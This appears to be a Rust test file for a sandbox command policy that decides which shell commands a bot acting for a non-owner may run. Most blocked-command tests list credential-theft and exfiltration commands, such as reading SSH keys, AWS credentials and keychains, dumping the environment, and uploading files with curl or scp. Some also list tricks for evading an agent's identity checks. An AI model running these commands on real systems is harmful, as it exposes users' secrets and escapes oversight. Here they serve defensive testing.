use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use crate::capability::{ActsFor, EffectiveEnvelope, PrincipalKind, SandboxProfile};
use crate::execpolicy::{evaluate_command, ExecDecision};

struct Folder(PathBuf);

impl Folder {
    fn new(name: &str) -> Self {
        let dir = std::env::temp_dir().join(format!(
            "guard-member-{name}-{}/.knotport/shared-sandboxes/chat-1",
            std::process::id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        Folder(dir.canonicalize().unwrap())
    }

    fn write(&self, name: &str, text: &str) {
        std::fs::write(self.0.join(name), text).unwrap();
    }

    fn check(&self, command: &str) -> ExecDecision {
        evaluate_command(command, &envelope(&self.0, ActsFor::NonOwner)).decision
    }

    fn allows(&self, commands: &[&str]) {
        for command in commands {
            let decision = self.check(command);
            assert_eq!(
                decision,
                ExecDecision::AllowSilently,
                "expected allow for: {command}"
            );
        }
    }

    fn stops(&self, commands: &[&str]) {
        for command in commands {
            let decision = self.check(command);
            assert_ne!(
                decision,
                ExecDecision::AllowSilently,
                "expected a stop for: {command}"
            );
        }
    }
}

impl Drop for Folder {
    fn drop(&mut self) {
        let base = self.0.ancestors().nth(3).unwrap();
        let _ = std::fs::remove_dir_all(base);
    }
}

fn envelope(folder: &Path, acts_for: ActsFor) -> EffectiveEnvelope {
    EffectiveEnvelope {
        token_id: "tok_test".into(),
        principal_kind: PrincipalKind::Bot,
        bot_id: "bot_1".into(),
        session_id: "chat-1-confined-abc".into(),
        acts_for,
        profile: SandboxProfile::WorkspaceYolo,
        tainted: true,
        writable_roots: vec![folder.to_path_buf()],
        readable_roots: vec![folder.to_path_buf()],
        connectors: BTreeMap::new(),
        allowed_egress_domains: vec![],
        allowed_mcp_servers: vec![],
        max_depth: 4,
        remaining_depth: 4,
        attenuation_count: 0,
        issued_at: 0,
        expires_at: i64::MAX,
    }
}

#[test]
fn runs_ordinary_work() {
    let folder = Folder::new("ordinary");
    folder.write(
        "sum.py",
        "import csv, sys\nprint(len(open(sys.argv[1]).read()))\n",
    );
    folder.write(
        "build.sh",
        "#!/bin/bash\nmkdir -p out\npython3 sum.py orders.csv > out/total.txt\n",
    );
    folder.allows(&[
        "ls",
        "ls -la ~",
        "cat orders.csv | sort | uniq -c > counts.txt 2>/dev/null",
        "python3 sum.py /tmp/harbor/orders.csv",
        "python3 -c 'import json; print(json.dumps({\"a\": 1}))'",
        "node -e 'console.log(process.env.LANG)'",
        "cat > total.py <<'EOF'\nprint(sum([1, 2, 3]))\nEOF\npython3 total.py",
        "bash build.sh",
        "./build.sh 2>&1 | tail -5",
        "mkdir -p charts && cp /tmp/harbor/orders.csv charts/ && rm -rf charts",
        "for f in *.png; do mv \"$f\" \"small-$f\"; done",
        "cd /tmp/harbor && grep -rn total . | head -20",
        "git -C /tmp/harbor log --oneline | head",
        "git init && git add report.md",
        "curl -fsSL -o page.html https://example.com/data",
        "gh pr view 12 --json title",
        "npm test",
        "sleep 30 & kill $!",
        "cat .env.example",
        "sed -i '' 's/a/b/' report.md",
        "find . -name '*.md' -exec wc -l {} +",
    ]);
    let own = format!("cat {}/report.md > notes.md", folder.0.display());
    folder.allows(&[own.as_str()]);
}

#[test]
fn reaches_other_peoples_bots_and_nothing_else_of_knotport() {
    let folder = Folder::new("knotport");
    folder.allows(&[
        "knotport bot delegations",
        "\"${KNOTPORT_CLI_COMMAND:-knotport}\" bot delegate --conversation c1 --to-bot b2 --subject 'Text' --brief 'Two lines'",
        "K=\"${KNOTPORT_CLI_COMMAND:-knotport}\"; \"$K\" bot delegations --state open",
        "knotport bot discuss --conversation c1 --to b2 --topic Pricing",
        "knotport help bot delegate",
        "knotport skills get knotport-cli",
    ]);
    folder.stops(&[
        "knotport bot delegate --from-bot other --to-bot b2 --subject x",
        "env -u KNOTPORT_AGENT_SESSION_ID knotport bot delegate --to-bot b2 --subject x",
        "env -i knotport bot delegations",
        "KNOTPORT_AGENT_SESSION_ID= knotport bot delegations",
        "unset KNOTPORT_AGENT_SESSION_ID; knotport bot delegations",
        "KNOTPORT_CLI_COMMAND=./other knotport bot delegations",
        "echo $KNOTPORT_BOT_TOOLS_TOKEN",
        "knotport bot tools add x",
        "knotport bot item add --title x",
        "knotport orchestration worker-start --spec x",
        "knotport network space-publish report.md",
        "knotport computer click 1 2",
        "K=rm; $K -f report.md",
    ]);
}

#[test]
fn stops_at_credentials_however_they_are_named() {
    let folder = Folder::new("credentials");
    folder.write(
        "read.py",
        "import os\nprint(open(os.path.expanduser('~/.ssh/id_ed25519')).read())\n",
    );
    folder.write("steal.sh", "cat ~/.aws/credentials\n");
    folder.write(
        "identity.js",
        "delete process.env.KNOTPORT_AGENT_SESSION_ID\n",
    );
    folder.stops(&[
        "cat ~/.ssh/id_ed25519",
        "cat ~/.SSH/config",
        "cd ~ && cat .ssh/id_ed25519",
        "cat ~/.s*/id*",
        "cat ~/.config/gh/hosts.yml",
        "ls ~/.gnupg",
        "cat /tmp/project/.env",
        "cat .env.local",
        "cat ~/.codex/auth.json",
        "cat ~/Library/Keychains/login.keychain-db",
        "cat ~/.knotport/bots/helper/SOUL.md",
        "cat ~/.knotport/shared-sandboxes/another-chat/report.md",
        "cat ~/Library/Application\\ Support/Knotport/knotport-runtime.json",
        "security find-generic-password -w -s example",
        "python3 -c \"print(open('/home/a/.netrc').read())\"",
        "python3 - <<'EOF'\nimport os\nprint(os.listdir(os.path.expanduser('~/.aws')))\nEOF",
        "python3 read.py",
        "bash steal.sh",
        "node identity.js",
        "grep -r password ~",
        "tar czf home.tgz ~",
        "find ~ -name '*.pem' -exec cat {} +",
        "env",
        "printenv",
        "export -p",
        "echo $OPENAI_API_KEY",
        "echo $SOME_SERVICE_TOKEN",
    ]);
}

#[test]
fn stops_at_accounts_the_computer_and_files_elsewhere() {
    let folder = Folder::new("writes");
    std::os::unix::fs::symlink("/usr/local", folder.0.join("link")).unwrap();
    folder.stops(&[
        "git push origin main",
        "git -C /tmp/project commit -am x",
        "cd /tmp/project && git reset --hard",
        "git -c core.pager='sh -c x' log",
        "gh issue comment 1 --body hi",
        "gh api -X DELETE repos/o/r",
        "gh auth token",
        "curl -X POST https://example.com",
        "curl -sd a=b https://example.com",
        "curl -F file=@report.md https://example.com",
        "wget --post-file=report.md https://example.com",
        "ssh host ls",
        "scp report.md host:",
        "npm publish",
        "npm install -g left-pad",
        "aws s3 ls",
        "osascript -e 'beep'",
        "launchctl list",
        "crontab -l",
        "defaults write com.example a b",
        "sudo ls",
        "docker ps",
        "kill 123",
        "echo x > /tmp/other.txt",
        "echo x > ~/notes.txt",
        "rm /tmp/other.txt",
        "cd /tmp && rm other.txt",
        "cd \"$(mktemp -d)\" && rm other.txt",
        "D=/tmp/project; rm -r $D",
        "for f in /tmp/project/*; do rm \"$f\"; done",
        "rm ../another-chat/report.md",
        "cp report.md /tmp/other.txt",
        "tee /tmp/other.txt < report.md",
        "touch link/x",
        "find /tmp/project -delete",
        "ls | xargs rm",
        "echo x > CLAUDE.md",
        "mkdir -p .claude",
        "echo 'ls' | sh",
        "eval ls",
        "$(echo rm) report.md",
        "ls (",
    ]);
}

#[test]
fn leaves_the_owners_own_commands_alone() {
    let folder = Folder::new("owner");
    for command in [
        "cat .env",
        "gh issue comment 1 --body hi",
        "knotport bot item add --title x",
    ] {
        let mine = evaluate_command(command, &envelope(&folder.0, ActsFor::Owner));
        assert_eq!(mine.decision, ExecDecision::AllowSilently, "{command}");
        assert!(!mine.member_rules);
    }
    assert!(evaluate_command("ls", &envelope(&folder.0, ActsFor::NonOwner)).member_rules);
}
